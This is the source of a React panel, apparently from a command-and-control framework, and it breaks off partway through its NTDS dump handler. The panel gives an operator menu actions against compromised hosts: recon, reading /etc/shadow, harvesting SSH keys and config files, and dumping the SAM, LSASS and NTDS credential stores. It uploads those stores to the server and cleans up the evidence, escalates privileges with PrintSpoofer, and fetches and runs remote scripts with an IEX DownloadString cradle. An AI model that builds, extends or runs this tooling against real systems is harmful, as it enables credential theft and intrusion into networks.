import React, { useState, useCallback, useEffect, useRef } from "react";
import { useAgentStore } from "../../stores/agents";
import { useToastStore } from "../../stores/toast";
import { relativeTime, shortId, getAgentStatus } from "../../lib/utils";
import { Trash2, Monitor, MousePointer, Copy, Crosshair, Timer, Power, Zap, List, Network, Cog, CalendarClock, Shield, FolderOpen, Upload, Database, Search, Key, Settings, Code, ArrowUpCircle } from "lucide-react";
import { useConnectionStore } from "../../stores/connection";
import { useListenerStore } from "../../stores/listeners";
import { ParadigmClient } from "../../api/client";
import { ContextMenu, type ContextMenuItem } from "./ContextMenu";
import { SleepDialog } from "../dialogs/SleepDialog";
import { DumpHashesDialog } from "../dialogs/DumpHashesDialog";
import { DumpLsassDialog } from "../dialogs/DumpLsassDialog";
import { DumpNtdsDialog } from "../dialogs/DumpNtdsDialog";
import { PrintSpooferDialog, type PrintSpooferConfig } from "../dialogs/PrintSpooferDialog";
import { SnafflerScanDialog } from "../dialogs/SnafflerScanDialog";
import { runSnafflerScan } from "../../lib/snafflerScan";
import { useActionTabStore, buildLsCommand, buildDrivesCommand, buildUploadCommand, UPLOAD_SIZE_WARN_MB, joinWindowsPath, generateSamTempPath, buildRegSaveCommand, buildDownloadCommand, buildCleanupCommand, buildSamUploadCommand, samDumpUploadedFilename, parseSecretsDump, parseDcc2, parseLsaSecrets, generateLsassTempPath, buildGzipCommand, lsassGzPath, buildLsassUploadCommand, lsassDumpUploadedFilename, parsePypykatzJson, NTDS_REGPATH_CMD, generateNtdsTempPaths, ntdsGzPath } from "../../stores/actionTabs";
import { waitForJob } from "../../lib/jobWaiter";
import { useEventStore } from "../../stores/events";

const activeHashDumps = new Set<string>();
const activeLsassDumps = new Set<string>();
const activeNtdsDumps = new Set<string>();
const activePrivescs = new Set<string>();

function guessOs(hostname: string): "WIN" | "LNX" | "MAC" | "UNK" {
  const h = hostname.toLowerCase();
  if (h.includes("win") || h.includes("dc") || h.includes("srv") || h.includes("desktop")) return "WIN";
  if (h.includes("mac") || h.includes("mbp") || h.includes("imac")) return "MAC";
  if (h.includes("nix") || h.includes("nux") || h.includes("ubuntu") || h.includes("kali") || h.includes("debian")) return "LNX";
  return "WIN"; // default to WIN since we're targeting Windows with PS stager
}

const OS_COLORS: Record<string, string> = {
  WIN: "var(--info)",
  LNX: "var(--success)",
  MAC: "var(--warning)",
  UNK: "var(--text-muted)",
};

const ARCH_COLORS: Record<string, string> = {
  x64: "var(--success)",
  x86: "var(--warning)",
};

const FLEX_COL = "cwd"; // absorbs remaining space (1fr max)

const COLUMNS = [
  { key: "idx", label: "#", minWidth: 24, defaultWidth: 32 },
  { key: "os", label: "OS", minWidth: 32, defaultWidth: 48 },
  { key: "user", label: "User", minWidth: 60, defaultWidth: 110 },
  { key: "host", label: "Host", minWidth: 60, defaultWidth: 130 },
  { key: "domain", label: "Domain", minWidth: 50, defaultWidth: 110 },
  { key: "pid", label: "PID", minWidth: 36, defaultWidth: 56 },
  { key: "arch", label: "Arch", minWidth: 32, defaultWidth: 48 },
  { key: "proc", label: "Proc", minWidth: 50, defaultWidth: 110 },
  { key: "sleep", label: "Sleep", minWidth: 36, defaultWidth: 56 },
  { key: "cwd", label: "CWD", minWidth: 60, defaultWidth: 200 },
  { key: "ip", label: "IP", minWidth: 60, defaultWidth: 130 },
  { key: "first", label: "First", minWidth: 40, defaultWidth: 72 },
  { key: "seen", label: "Seen", minWidth: 40, defaultWidth: 72 },
  { key: "actions", label: "", minWidth: 24, defaultWidth: 24 },
] as const;

function ColResizeHandle({ onResize }: { onResize: (delta: number) => void }) {
  const dragging = useRef(false);

  const onMouseDown = useCallback(
    (e: React.MouseEvent) => {
      e.preventDefault();
      e.stopPropagation();
      dragging.current = true;
      const startX = e.clientX;

      const onMouseMove = (ev: MouseEvent) => {
        if (!dragging.current) return;
        onResize(ev.clientX - startX);
      };

      const onMouseUp = (ev: MouseEvent) => {
        dragging.current = false;
        onResize(ev.clientX - startX);
        document.removeEventListener("mousemove", onMouseMove);
        document.removeEventListener("mouseup", onMouseUp);
        document.body.style.cursor = "";
        document.body.style.userSelect = "";
      };

      document.body.style.cursor = "col-resize";
      document.body.style.userSelect = "none";
      document.addEventListener("mousemove", onMouseMove);
      document.addEventListener("mouseup", onMouseUp);
    },
    [onResize],
  );

  return (
    <div
      onMouseDown={onMouseDown}
      style={{
        position: "absolute",
        right: 0,
        top: 0,
        bottom: 0,
        width: "5px",
        cursor: "col-resize",
        zIndex: 1,
      }}
      onMouseEnter={(e) => (e.currentTarget.style.backgroundColor = "var(--border-bright)")}
      onMouseLeave={(e) => {
        if (!dragging.current) e.currentTarget.style.backgroundColor = "";
      }}
    />
  );
}

export function AgentsPanel() {
  const { agents, selectedAgentId, selectAgent, removeAgent } = useAgentStore();
  const { serverUrl, token } = useConnectionStore();
  const { listeners } = useListenerStore();
  const { addToast } = useToastStore();
  const [contextMenu, setContextMenu] = useState<{
    x: number;
    y: number;
    agentId: string;
  } | null>(null);
  const [sleepAgent, setSleepAgent] = useState<string | null>(null);
  const [dumpHashesAgent, setDumpHashesAgent] = useState<string | null>(null);
  const [dumpLsassAgent, setDumpLsassAgent] = useState<string | null>(null);
  const [dumpNtdsAgent, setDumpNtdsAgent] = useState<string | null>(null);
  const [snafflerScanAgent, setSnafflerScanAgent] = useState<string | null>(null);
  const [printSpooferAgent, setPrintSpooferAgent] = useState<string | null>(null);
  const [scripts, setScripts] = useState<{ name: string; size: number }[]>([]);
  const [colWidths, setColWidths] = useState<number[]>(() => COLUMNS.map((c) => c.defaultWidth));
  const dragStart = useRef<number[]>([]);

  const makeResizeHandler = useCallback(
    (colIdx: number) => {
      let snapshotted = false;
      return (delta: number) => {
        if (!snapshotted) {
          dragStart.current = [...colWidths];
          snapshotted = true;
        }
        setColWidths((prev) => {
          const base = dragStart.current.length ? dragStart.current : prev;
          const next = [...base];
          next[colIdx] = Math.max(COLUMNS[colIdx].minWidth, base[colIdx] + delta);
          return next;
        });
      };
    },
    [colWidths],
  );

  const gridTemplate = colWidths
    .map((w, i) => {
      const min = COLUMNS[i].minWidth;
      if (COLUMNS[i].key === FLEX_COL) return `minmax(${min}px, 1fr)`;
      return `minmax(${min}px, ${w}px)`;
    })
    .join(" ");

  // Re-render every 2s so relative timestamps ("Seen", "First") stay fresh
  const [, setTick] = useState(0);
  useEffect(() => {
    const id = setInterval(() => setTick((t) => t + 1), 2000);
    return () => clearInterval(id);
  }, []);

  useEffect(() => {
    if (!serverUrl || !token) return;
    const client = new ParadigmClient(serverUrl, token);
    client.getScripts().then(setScripts).catch(() => {});
  }, [serverUrl, token]);

  const handleDelete = async (e: React.MouseEvent, id: string) => {
    e.stopPropagation();
    try {
      const client = new ParadigmClient(serverUrl, token);
      await client.deleteAgent(id);
      removeAgent(id);
      addToast("Agent deleted", "success");
    } catch {
      // Event will handle removal
    }
  };

  const handleContextMenu = useCallback((e: React.MouseEvent, agentId: string) => {
    e.preventDefault();
    setContextMenu({ x: e.clientX, y: e.clientY, agentId });
  }, []);

  const contextMenuItems = useCallback((): ContextMenuItem[] => {
    if (!contextMenu) return [];
    const agent = agents.find((a) => a.id === contextMenu.agentId);
    if (!agent) return [];
    const isLinux = agent.os === "linux";
    const enqueue = async (cmd: string, label?: string) => {
      try {
        const client = new ParadigmClient(serverUrl, token);
        await client.enqueue(agent.id, cmd);
        addToast(`${label || cmd} sent to ${agent.username}@${agent.hostname}`, "info");
      } catch { /* socket handles it */ }
    };

    // Platform-specific recon items
    const reconItems: ContextMenuItem[] = isLinux ? [
      { label: "Get processes", icon: <List size={12} />, onClick: () => enqueue("ps auxf", "Get processes") },
      { label: "Get netstat", icon: <Network size={12} />, onClick: () => enqueue("ss -tlnp", "Get netstat") },
      { label: "Get services", icon: <Cog size={12} />, onClick: () => enqueue("systemctl list-units --type=service --state=running --no-pager", "Get services") },
      { label: "Get crontabs", icon: <CalendarClock size={12} />, onClick: () => enqueue("for u in $(cut -f1 -d: /etc/passwd); do echo \"=== $u ===\"; crontab -l -u $u 2>/dev/null; done; cat /etc/crontab 2>/dev/null; ls -la /etc/cron.* 2>/dev/null", "Get crontabs") },
      { label: "Get privileges", icon: <Shield size={12} />, onClick: () => enqueue("id && sudo -l 2>/dev/null", "Get privileges") },
      { label: "SUID binaries", icon: <Shield size={12} />, onClick: () => enqueue("find / -perm -4000 -type f 2>/dev/null", "SUID binaries") },
      { label: "File browser", icon: <FolderOpen size={12} />, onClick: async () => {
          const startPath = agent.cwd || "/";
          useActionTabStore.getState().initFileBrowser(agent.id, startPath);
          await enqueue(buildLsCommand(startPath), "File browser");
        },
      },
    ] : [
      { label: "Get processes", icon: <List size={12} />, onClick: () => enqueue("tasklist /V", "Get processes") },
      { label: "Get netstat", icon: <Network size={12} />, onClick: () => enqueue("netstat -ano", "Get netstat") },
      { label: "Get services", icon: <Cog size={12} />, onClick: () => enqueue("Get-CimInstance Win32_Service | Select-Object Name,DisplayName,State,PathName,ProcessId | ConvertTo-Csv -NoTypeInformation", "Get services") },
      { label: "Get scheduled tasks", icon: <CalendarClock size={12} />, onClick: () => enqueue("schtasks /query /fo CSV /v", "Get scheduled tasks") },
      { label: "Get privileges", icon: <Shield size={12} />, onClick: () => enqueue("whoami /priv", "Get privileges") },
      { label: "File browser", icon: <FolderOpen size={12} />, onClick: async () => {
          const startPath = agent.cwd || "C:\\";
          useActionTabStore.getState().initFileBrowser(agent.id, startPath);
          const client = new ParadigmClient(serverUrl, token);
          await Promise.all([
            client.enqueue(agent.id, buildLsCommand(startPath)),
            client.enqueue(agent.id, buildDrivesCommand()),
          ]);
          addToast(`File browser opened for ${agent.username}@${agent.hostname}`, "info");
        },
      },
      { label: "Snaffler scan", icon: <Search size={12} />, onClick: () => setSnafflerScanAgent(agent.id) },
    ];

    // Platform-specific credential items
    const credentialItems: ContextMenuItem[] = isLinux ? [
      { label: "Read /etc/shadow", icon: <Database size={12} />, color: "var(--warning)", onClick: () => enqueue("cat /etc/shadow 2>/dev/null || echo 'Permission denied'", "Read shadow") },
      { label: "SSH keys", icon: <Key size={12} />, color: "var(--warning)", onClick: () => enqueue("find / -name id_rsa -o -name id_ed25519 -o -name id_ecdsa 2>/dev/null | while read f; do echo \"=== $f ===\"; cat \"$f\"; done", "SSH keys") },
      { label: "Interesting files", icon: <Search size={12} />, color: "var(--warning)", onClick: () => enqueue("find / -name '*.conf' -o -name '*.config' -o -name '*.ini' -o -name '.env' -o -name 'wp-config.php' 2>/dev/null | head -50", "Interesting files") },
    ] : [
      { label: "Dump SAM", icon: <Database size={12} />, color: "var(--warning)", onClick: () => setDumpHashesAgent(agent.id) },
      { label: "Dump LSASS", icon: <Zap size={12} />, color: "var(--error)", onClick: () => setDumpLsassAgent(agent.id) },
      { label: "Dump NTDS", icon: <Database size={12} />, color: "var(--error)", onClick: () => setDumpNtdsAgent(agent.id) },
    ];

    // Platform-specific priv esc items
    const privEscItems: ContextMenuItem[] = isLinux ? [
      { label: "sudo -l", icon: <ArrowUpCircle size={12} />, color: "var(--warning)", onClick: () => enqueue("sudo -l 2>&1", "sudo -l") },
      { label: "SUID/SGID", icon: <ArrowUpCircle size={12} />, color: "var(--warning)", onClick: () => enqueue("find / -perm -4000 -o -perm -2000 -type f 2>/dev/null", "SUID/SGID") },
      { label: "Capabilities", icon: <Shield size={12} />, color: "var(--warning)", onClick: () => enqueue("getcap -r / 2>/dev/null", "Capabilities") },
      { label: "Writable /etc/passwd", icon: <Shield size={12} />, color: "var(--error)", onClick: () => enqueue("ls -la /etc/passwd /etc/shadow 2>/dev/null; test -w /etc/passwd && echo 'WRITABLE: /etc/passwd' || echo 'not writable'", "Check /etc/passwd") },
    ] : [
      { label: "PrintSpoofer (SeImpersonate)", icon: <ArrowUpCircle size={12} />, color: "var(--warning)", onClick: () => setPrintSpooferAgent(agent.id) },
    ];

    // Scripts submenu (Windows PowerShell only)
    const scriptItems: ContextMenuItem[] = (!isLinux && scripts.length > 0) ? [{
      label: "Scripts",
      icon: <Code size={12} />,
      children: scripts.map((s) => ({
        label: s.name.replace(/\.ps1$/i, ""),
        icon: <Code size={12} />,
        onClick: () => {
          const lsnr = listeners.find((l) => l.id === agent.listener_id);
          if (!lsnr) { addToast("No listener found for this agent", "error"); return; }
          const proto = lsnr.tls ? "https" : "http";
          const url = `${proto}://${lsnr.callback_host}:${lsnr.callback_port}/scripts/${s.name}`;
          const cmd = `IEX (New-Object Net.WebClient).DownloadString('${url}')`;
          enqueue(cmd, `Script "${s.name}"`);
        },
      })),
    }] : [];

    return [
      {
        label: "Select agent",
        icon: <Crosshair size={12} />,
        onClick: () => {
          selectAgent(agent.id);
          useActionTabStore.getState().setActiveTab("log");
          addToast(`Selected ${agent.username}@${agent.hostname}`, "info");
        },
      },
      {
        label: "Copy ID",
        icon: <Copy size={12} />,
        onClick: () => {
          navigator.clipboard?.writeText(agent.id);
          addToast("Agent ID copied", "success");
        },
      },
      {
        label: "Actions",
        icon: <Zap size={12} />,
        children: [
          { label: "Recon", icon: <Search size={12} />, children: reconItems },
          { label: "Credentials", icon: <Key size={12} />, color: "var(--warning)", children: credentialItems },
          { label: "Priv Esc", icon: <ArrowUpCircle size={12} />, color: "var(--warning)", children: privEscItems },
          ...scriptItems,
          {
            label: "Agent",
            icon: <Settings size={12} />,
            children: [
              {
                label: "Upload file",
                icon: <Upload size={12} />,
                onClick: () => {
                  const input = document.createElement("input");
                  input.type = "file";
                  input.onchange = async () => {
                    const file = input.files?.[0];
                    if (!file) return;
                    const sizeMB = file.size / (1024 * 1024);
                    if (sizeMB > UPLOAD_SIZE_WARN_MB) {
                      if (!window.confirm(`File is ${sizeMB.toFixed(1)} MB. Uploads over ${UPLOAD_SIZE_WARN_MB} MB may be slow or fail. Continue?`)) return;
                    }
                    try {
                      const buf = await file.arrayBuffer();
                      const bytes = new Uint8Array(buf);
                      let binary = "";
                      for (let i = 0; i < bytes.length; i++) binary += String.fromCharCode(bytes[i]);
                      const base64 = btoa(binary);
                      const targetDir = agent.cwd || (isLinux ? "/tmp" : "C:\\");
                      const remotePath = isLinux ? `${targetDir}/${file.name}` : joinWindowsPath(targetDir, file.name);
                      const client = new ParadigmClient(serverUrl, token);
                      await client.enqueue(agent.id, buildUploadCommand(remotePath, base64));
                      addToast("Upload job queued", "success");
                    } catch {
                      addToast("Failed to queue upload", "error");
                    }
                  };
                  input.click();
                },
              },
              {
                label: "Sleep timer",
                icon: <Timer size={12} />,
                onClick: () => setSleepAgent(agent.id),
              },
            ],
          },
        ],
      },
      {
        label: "Kill agent",
        icon: <Power size={12} />,
        color: "var(--error)",
        onClick: async () => {
          try {
            const client = new ParadigmClient(serverUrl, token);
            await client.enqueue(agent.id, "__kill__");
            addToast(`Kill sent to ${agent.username}@${agent.hostname}`, "info");
          } catch { /* socket handles it */ }
        },
      },
      {
        label: "Delete agent",
        icon: <Trash2 size={12} />,
        color: "var(--error)",
        onClick: async () => {
          try {
            const client = new ParadigmClient(serverUrl, token);
            await client.deleteAgent(agent.id);
            removeAgent(agent.id);
            addToast("Agent deleted", "success");
          } catch { /* socket handles it */ }
        },
      },
    ];
  }, [contextMenu, agents, selectAgent, removeAgent, serverUrl, token, addToast, setSleepAgent, setDumpHashesAgent, setDumpLsassAgent, setDumpNtdsAgent, setSnafflerScanAgent, setPrintSpooferAgent, scripts, listeners]);

  return (
    <div className="flex flex-col min-h-0 h-full" style={{ backgroundColor: "var(--bg-primary)" }}>
      {/* Table header */}
      <div
        className="grid px-4 text-[10px] font-mono font-semibold uppercase tracking-[0.15em] shrink-0 table-header-glow"
        style={{ color: "var(--text-muted)", borderBottom: "1px solid var(--border)", background: "linear-gradient(180deg, rgba(28, 28, 33, 0.8) 0%, var(--bg-primary) 100%)", paddingTop: 4, paddingBottom: 4, gridTemplateColumns: gridTemplate }}
      >
        {COLUMNS.map((col, i) => (
          <span
            key={col.key}
            className="relative select-none"
            style={col.key === "idx" ? { color: "var(--text-muted)", opacity: 0.5 } : undefined}
          >
            {col.label}
            {i < COLUMNS.length - 1 && <ColResizeHandle onResize={makeResizeHandler(i)} />}
          </span>
        ))}
      </div>

      {/* Rows */}
      <div className="flex-1 overflow-y-auto overflow-x-auto">
        {agents.length === 0 ? (
          <div className="flex flex-col items-center justify-center py-12 gap-4" style={{ marginTop: 60 }}>
            <div className="radar-container">
              <div className="radar-ring" />
              <div className="radar-ring-inner" />
              <div className="radar-crosshair-h" />
              <div className="radar-crosshair-v" />
              <div className="radar-sweep-line" />
              <div className="radar-dot" />
              <div className="radar-ping" />
            </div>
            <span className="text-xs font-mono text-shimmer tracking-[0.25em]">
              SCANNING FOR AGENTS
            </span>
          </div>
        ) : (
          agents.map((agent, i) => {
            const isSelected = agent.id === selectedAgentId;
            const os = guessOs(agent.hostname);
            const status = getAgentStatus(agent);
            const statusColor = status === "killed" ? "var(--error)" : status === "dead" ? "var(--warning)" : "var(--success)";
            const rowOpacity = status === "killed" ? 0.4 : status === "dead" ? 0.5 : undefined;
            return (
              <div
                key={agent.id}
                className={`grid px-4 font-mono text-[11px] cursor-pointer items-center group row-accent-hover row-scanline row-enter${isSelected ? " row-selected-active" : ""}`}
                style={{
                  gridTemplateColumns: gridTemplate,
                  backgroundColor: !isSelected && status === "killed" ? "rgba(239, 68, 68, 0.04)" : undefined,
                  borderLeftColor: isSelected ? "var(--accent)" : status === "killed" ? "var(--error)" : status === "dead" ? "var(--warning)" : undefined,
                  borderLeftWidth: (!isSelected && (status === "killed" || status === "dead")) ? "2px" : undefined,
                  borderLeftStyle: (!isSelected && (status === "killed" || status === "dead")) ? "solid" : undefined,
                  opacity: rowOpacity,
                  paddingTop: 10, paddingBottom: 10,
                }}
                onDoubleClick={() => { selectAgent(agent.id); useActionTabStore.getState().setActiveTab("log"); }}
                onContextMenu={(e) => handleContextMenu(e, agent.id)}
              >
                <span style={{ color: "var(--text-muted)", opacity: 0.5 }}>{i + 1}</span>
                <span>
                  <span
                    className="text-[9px] font-bold uppercase"
                    style={{ color: OS_COLORS[os] }}
                  >
                    {os}
                  </span>
                </span>
                <span className="truncate font-semibold" style={{ color: "var(--text-primary)" }}>{agent.username}</span>
                <span className="truncate flex items-center gap-1.5" style={{ color: "var(--text-secondary)" }}>
                  {agent.hostname}
                  <span
                    className={`inline-block w-1.5 h-1.5 rounded-full shrink-0${status === "alive" ? " status-dot-glow" : ""}${isSelected && status === "alive" ? " pulse-dot" : ""}`}
                    style={{ backgroundColor: statusColor, color: statusColor }}
                  />
                </span>
                <span className="truncate" style={{ color: "var(--text-muted)" }} title={agent.domain}>{agent.domain || "—"}</span>
                <span style={{ color: "var(--text-muted)" }}>{agent.pid}</span>
                <span>
                  {agent.arch && agent.arch !== "unknown" ? (
                    <span
                      className="text-[9px] font-bold uppercase"
                      style={{ color: ARCH_COLORS[agent.arch] || "var(--text-muted)" }}
                    >
                      {agent.arch}
                    </span>
                  ) : (
                    <span style={{ color: "var(--text-muted)" }}>—</span>
                  )}
                </span>
                <span className="truncate" style={{ color: "var(--text-muted)" }} title={agent.proc}>
                  {agent.proc && agent.proc !== "unknown" ? agent.proc : "—"}
                </span>
                <span style={{ color: "var(--text-muted)" }}>
                  {agent.sleep != null ? `${agent.sleep}s` : "—"}
                </span>
                <span className="truncate" style={{ color: "var(--text-muted)" }} title={agent.cwd}>{agent.cwd}</span>
                <span style={{ color: "var(--text-secondary)" }}>{agent.ip}</span>
                <span style={{ color: "var(--text-muted)" }}>{relativeTime(agent.first_seen)}</span>
                <span style={{ color: "var(--text-muted)" }}>{relativeTime(agent.last_seen)}</span>
                <button
                  className="opacity-0 group-hover:opacity-100 transition-opacity p-0.5 rounded btn-ghost"
                  onClick={(e) => handleDelete(e, agent.id)}
                  title={`Delete ${shortId(agent.id)}`}
                >
                  <Trash2 size={11} style={{ color: "var(--error)" }} />
                </button>
              </div>
            );
          })
        )}
      </div>

      {/* Context menu */}
      {contextMenu && (
        <ContextMenu
          x={contextMenu.x}
          y={contextMenu.y}
          items={contextMenuItems()}
          onClose={() => setContextMenu(null)}
        />
      )}

      {/* Sleep timer dialog */}
      {sleepAgent && (() => {
        const agent = agents.find((a) => a.id === sleepAgent);
        return agent ? (
          <SleepDialog agent={agent} onClose={() => setSleepAgent(null)} />
        ) : null;
      })()}

      {/* Dump hashes dialog */}
      {dumpHashesAgent && (() => {
        const agent = agents.find((a) => a.id === dumpHashesAgent);
        if (!agent) return null;
        return (
          <DumpHashesDialog
            onConfirm={async (tempDir, timeout) => {
              const jobTimeout = timeout * 1000;
              if (activeHashDumps.has(agent.id)) {
                addToast("SAM dump already running for this agent", "error");
                return;
              }
              activeHashDumps.add(agent.id);
              setDumpHashesAgent(null);
              const { addEvent } = useEventStore.getState();
              const { addSamDumpResult } = useActionTabStore.getState();
              const label = `${agent.username}@${agent.hostname}`;
              const hives = ["SAM", "SYSTEM", "SECURITY"] as const;
              const tempPaths = Object.fromEntries(hives.map((h) => [h, generateSamTempPath(h, tempDir)])) as Record<typeof hives[number], string>;

              try {
                addToast("SAM dump: saving hives...", "info");
                addEvent("job_queued", `SAM dump started for ${label}`);
                const client = new ParadigmClient(serverUrl, token);
                const saveJobs = await Promise.all(
                  hives.map((h) => client.enqueue(agent.id, buildRegSaveCommand(h, tempPaths[h]))),
                );

                const saveResults = await Promise.all(
                  saveJobs.map((j) => waitForJob(j.id, jobTimeout)),
                );
                for (const r of saveResults) {
                  if (r.ok === false) {
                    throw new Error(`reg save failed: ${r.result || "unknown error"}`);
                  }
                }

                addToast("SAM dump: uploading hives...", "info");
                const ulJobs = await Promise.all(
                  hives.map((h) => client.enqueue(agent.id, buildSamUploadCommand(tempPaths[h]))),
                );

                const ulResults = await Promise.all(
                  ulJobs.map((j) => waitForJob(j.id, jobTimeout)),
                );
                const uploadedFiles: Record<string, string> = {};
                for (let i = 0; i < hives.length; i++) {
                  const r = ulResults[i];
                  if (r.ok === false) {
                    throw new Error(`Upload ${hives[i]} failed: ${r.result || "unknown error"}`);
                  }
                  uploadedFiles[hives[i]] = samDumpUploadedFilename(tempPaths[hives[i]]);
                }

                for (const h of hives) {
                  client.enqueue(agent.id, buildCleanupCommand(tempPaths[h])).catch(() => {});
                }

                addToast("SAM dump: running secretsdump...", "info");
                const sdResult = await client.secretsdumpFromUploads(
                  uploadedFiles.SAM,
                  uploadedFiles.SYSTEM,
                  uploadedFiles.SECURITY,
                );

                const entries = parseSecretsDump(sdResult.output);
                const dcc2Entries = parseDcc2(sdResult.output);
                const lsaSecrets = parseLsaSecrets(sdResult.output);
                addSamDumpResult({
                  agentId: agent.id,
                  agentLabel: label,
                  entries,
                  dcc2Entries,
                  lsaSecrets,
                  raw: sdResult.output,
                  timestamp: new Date().toISOString(),
                });
                const parts: string[] = [`${entries.length} SAM`];
                if (dcc2Entries.length > 0) parts.push(`${dcc2Entries.length} cached`);
                if (lsaSecrets.length > 0) parts.push(`${lsaSecrets.length} LSA`);
                const summary = parts.join(", ");
                addEvent("job_done", `SAM dump completed for ${label}: ${summary}`);
                addToast(`SAM dump complete: ${summary}`, "success");
              } catch (err) {
                const msg = err instanceof Error ? err.message : String(err);
                addToast(`SAM dump failed: ${msg}`, "error");
                addEvent("error", `SAM dump failed for ${label}: ${msg}`);
                try {
                  const cleanupClient = new ParadigmClient(serverUrl, token);
                  for (const h of hives) {
                    cleanupClient.enqueue(agent.id, buildCleanupCommand(tempPaths[h])).catch(() => {});
                  }
                } catch { /* best effort */ }
              } finally {
                activeHashDumps.delete(agent.id);
              }
            }}
            onClose={() => setDumpHashesAgent(null)}
          />
        );
      })()}

      {/* Dump LSASS dialog */}
      {dumpLsassAgent && (() => {
        const agent = agents.find((a) => a.id === dumpLsassAgent);
        if (!agent) return null;
        return (
          <DumpLsassDialog
            onConfirm={async (dumpCmd, tempDir, timeout) => {
              const jobTimeout = timeout * 1000;
              if (activeLsassDumps.has(agent.id)) {
                addToast("LSASS dump already running for this agent", "error");
                return;
              }
              activeLsassDumps.add(agent.id);
              setDumpLsassAgent(null);
              const { addEvent } = useEventStore.getState();
              const { addSamDumpResult } = useActionTabStore.getState();
              const label = `${agent.username}@${agent.hostname}`;
              const dumpPath = generateLsassTempPath(tempDir);
              const gzPath = lsassGzPath(dumpPath);

              try {
                // Step 1: Check privileges
                addToast("LSASS dump: checking privileges...", "info");
                addEvent("job_queued", `LSASS dump started for ${label}`);
                const client = new ParadigmClient(serverUrl, token);

                const privJob = await client.enqueue(agent.id, "whoami.exe /priv");
                const privResult = await waitForJob(privJob.id, jobTimeout);
                if (privResult.ok === false) {
                  throw new Error(`Privilege check failed: ${privResult.result || "unknown"}`);
                }
                const privOutput = (privResult.result || "");
                // Check that SeDebugPrivilege is present AND enabled (not just listed as Disabled)
                const privLines = privOutput.split(/\r?\n/);
                const debugLine = privLines.find((l: string) => l.toLowerCase().includes("sedebugprivilege"));
                if (!debugLine) {
                  throw new Error("SeDebugPrivilege not available — need admin/SYSTEM");
                }
                if (/disabled/i.test(debugLine)) {
                  throw new Error("SeDebugPrivilege is present but Disabled — enable it or run as SYSTEM");
                }

                // Step 2: Find LSASS PID
                addToast("LSASS dump: finding LSASS PID...", "info");
                const pidJob = await client.enqueue(agent.id, "(Get-Process lsass).Id");
                const pidResult = await waitForJob(pidJob.id, jobTimeout);
                if (pidResult.ok === false || !pidResult.result) {
                  throw new Error(`Failed to get LSASS PID: ${pidResult.result || "no output"}`);
                }
                const pid = pidResult.result.trim();
                if (!/^\d+$/.test(pid)) {
                  throw new Error(`Invalid LSASS PID: ${pid}`);
                }

                // Step 3: Execute dump command
                addToast("LSASS dump: dumping process memory...", "info");
                const finalCmd = dumpCmd
                  .replace(/\{PID\}/gi, pid)
                  .replace(/\{PATH\}/gi, dumpPath);
                const dumpJob = await client.enqueue(agent.id, finalCmd);
                const dumpResult = await waitForJob(dumpJob.id, jobTimeout);
                if (dumpResult.ok === false) {
                  throw new Error(`Dump command failed: ${dumpResult.result || "unknown"}`);
                }

                // Step 3b: Verify dump file was actually created and has reasonable size
                const verifyCmd = `if(!(Test-Path '${dumpPath}')){throw 'Dump file not created - LSASS may be PPL-protected or blocked by AV'};$sz=(Get-Item '${dumpPath}').Length;if($sz -lt 1MB){throw "Dump file too small ($sz bytes) - may be corrupt or blocked"};$sz`;
                const verifyJob = await client.enqueue(agent.id, verifyCmd);
                const verifyResult = await waitForJob(verifyJob.id, jobTimeout);
                if (verifyResult.ok === false) {
                  throw new Error(`Dump verification failed: ${verifyResult.result || "unknown"}`);
                }
                addToast(`LSASS dump: ${(parseInt(verifyResult.result || "0", 10) / (1024 * 1024)).toFixed(0)} MB on disk`, "info");

                // Step 4: Compress minidump (300MB -> ~30-60MB)
                addToast("LSASS dump: compressing...", "info");
                const gzJob = await client.enqueue(agent.id, buildGzipCommand(dumpPath, gzPath));
                const gzResult = await waitForJob(gzJob.id, jobTimeout);
                if (gzResult.ok === false) {
                  throw new Error(`Compress failed: ${gzResult.result || "unknown"}`);
                }

                // Step 5: Upload compressed dump to server
                addToast("LSASS dump: uploading...", "info");
                const ulJob = await client.enqueue(agent.id, buildLsassUploadCommand(gzPath));
                const ulResult = await waitForJob(ulJob.id, jobTimeout);
                if (ulResult.ok === false) {
                  throw new Error(`Upload failed: ${ulResult.result || "unknown"}`);
                }
                const uploadedName = lsassDumpUploadedFilename(gzPath);

                // Step 6: Cleanup temp files on agent
                client.enqueue(agent.id, buildCleanupCommand(dumpPath)).catch(() => {});
                client.enqueue(agent.id, buildCleanupCommand(gzPath)).catch(() => {});

                // Step 7: Send to pypykatz (server reads from storage_dir)
                addToast("LSASS dump: running pypykatz...", "info");
                const pypyResult = await client.lsassdumpFromUpload(uploadedName);

                // Step 8: Parse and display
                const samResult = parsePypykatzJson(pypyResult, agent.id, label);
                addSamDumpResult(samResult);

                const parts: string[] = [];
                if (samResult.entries.length > 0) parts.push(`${samResult.entries.length} NTLM`);
                if (samResult.lsaSecrets.length > 0) parts.push(`${samResult.lsaSecrets.length} secrets`);
                const summary = parts.length > 0 ? parts.join(", ") : "no credentials found";
                addEvent("job_done", `LSASS dump completed for ${label}: ${summary}`);
                addToast(`LSASS dump complete: ${summary}`, "success");
              } catch (err) {
                const msg = err instanceof Error ? err.message : String(err);
                addToast(`LSASS dump failed: ${msg}`, "error");
                addEvent("error", `LSASS dump failed for ${label}: ${msg}`);
                try {
                  const cleanupClient = new ParadigmClient(serverUrl, token);
                  cleanupClient.enqueue(agent.id, buildCleanupCommand(dumpPath)).catch(() => {});
                  cleanupClient.enqueue(agent.id, buildCleanupCommand(gzPath)).catch(() => {});
                } catch { /* best effort */ }
              } finally {
                activeLsassDumps.delete(agent.id);
              }
            }}
            onClose={() => setDumpLsassAgent(null)}
          />
        );
      })()}

      {/* Dump NTDS dialog */}
      {dumpNtdsAgent && (() => {
        const agent = agents.find((a) => a.id === dumpNtdsAgent);
        if (!agent) return null;
        return (
          <DumpNtdsDialog
            onConfirm={async (dumpCmd, tempDir, timeout) => {
              const jobTimeout = timeout * 1000;
              if (activeNtdsDumps.has(agent.id)) {
                addToast("NTDS dump already running for this agent", "error");
                return;
              }
              activeNtdsDumps.add(agent.id);
              setDumpNtdsAgent(null);
              const { addEvent } = useEventStore.getState();
              const { addSamDumpResult } = useActionTabStore.getState();
              const label = `${agent.username}@${agent.hostname}`;
              const tempPaths = generateNtdsTempPaths(tempDir);

              try {
                // Step 1: Check NTDS path from registry (confirms DC)
                addToast("NTDS dump: checking registry...", "info");
                addEvent("job_queued", `NTDS dump started for ${label}`);
                const client = new ParadigmClient(serverUrl, token);

                const regJob = await client.enqueue(agent.id, NTDS_REGPATH_CMD);
                const regResult = await waitForJob(regJob.id, jobTimeout);
                if (regResult.ok === false || !regResult.result) {
